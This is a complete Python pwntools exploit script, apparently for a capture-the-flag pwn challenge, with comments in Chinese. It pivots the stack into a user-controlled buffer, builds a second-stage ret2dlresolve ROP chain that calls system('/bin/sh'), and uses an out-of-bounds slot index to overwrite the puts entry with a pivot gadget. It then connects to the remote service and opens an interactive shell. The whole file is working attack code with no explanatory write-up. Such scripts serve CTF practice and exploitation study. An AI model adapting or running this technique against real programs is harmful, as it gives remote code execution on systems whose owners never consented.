#!/usr/bin/env python3
from pwn import *

HOST = "chals1"
PORT = 50301

context.binary = elf = ELF("./chal", checksec=False)
context.log_level = "info"
# context.terminal = ["tmux", "split-window", "-h"]

callsign    = 0x404060
slot_addr   =  0x406060
puts_addr   = 0x404000

pop_rdi     = 0x40117a
mov_rsp_rdi = 0x40117c
ret         = 0x401016


# 一段 ROP
dist = 0xC00
start = callsign + dist

chain1 = flat(
    pop_rdi,
    start,
    mov_rsp_rdi,
)

# 二段 ROP
rop = ROP(elf)
context.log_level = "error"

candidates = []
for d in range(dist + 0x80, 0x1f00, 8):
    dl_try = Ret2dlresolvePayload(
        elf,
        symbol="system",
        args=["/bin/sh"],
        data_addr=callsign + d,
    )

    if dl_try.unreliable:   # 略過 pwntools 標記為 unreliable 的位置
        continue

    # 建立第二段 ROP
    rop_try = ROP(elf)
    rop_try.raw(ret)                # 對齊堆疊位址 
    rop_try.ret2dlresolve(dl_try)   # 交由 dynamic linker 解析 system 的 chain
    chain2_try = rop_try.chain()

    # 需要的最小 chain 長度
    chain_size_try = max(
        24,
        dist + len(chain2_try),
        d + len(dl_try.payload),
    )

    # 確認資料和 chain 有足夠間隔且 chain <= read 上限 (0x2000) 
    if d >= dist + len(chain2_try) + 0x80 and chain_size_try <= 0x2000:
        candidates.append(
            (chain_size_try, d, dl_try, rop_try, chain2_try)
        ) 


context.log_level = "info"

if not candidates:
    log.failure("找不到適合的 resolver 位置")
    raise SystemExit(1)

chain_size, data_off, dl, rop, chain2 = min(
    candidates,
    key=lambda item: item[0],
)
data_addr = callsign + data_off


# 重新計算 chain 長度
chain_size = max(
    len(chain1),
    dist + len(chain2),
    data_off + len(dl.payload),
)

assert chain_size <= 0x2000, f"chain 超過 read 上限：{chain_size:#x}"
assert data_off >= dist + len(chain2) + 0x80

# 填充 chain
chain = bytearray(chain_size)
chain[:len(chain1)] = chain1                                # 0~len(chain1): chain1
chain[dist:dist + len(chain2)] = chain2                     # 預留好的安全距離(0xc00)
chain[data_off:data_off + len(dl.payload)] = dl.payload     # 掃描找出來不衝突的位置


log.info(f"dl.unreliable = {dl.unreliable}")
log.info(f"dl.data_addr = {dl.data_addr:#x}")
log.info(f"dl.reloc_index = {dl.reloc_index:#x}")
log.info(f"chain size = {chain_size} bytes")
log.info(f"second stack = {start:#x}")
log.info(f"ROP chain:\n{rop.dump()}")


r = remote(HOST, PORT)

r.sendafter(b"callsign: ", bytes(chain))

r.recvuntil(b"slot: ")
slot_idx = (puts_addr - slot_addr) // 8
r.sendline(str(slot_idx).encode())

r.recvuntil(b"value: ")
r.sendline(str(mov_rsp_rdi).encode())

r.interactive()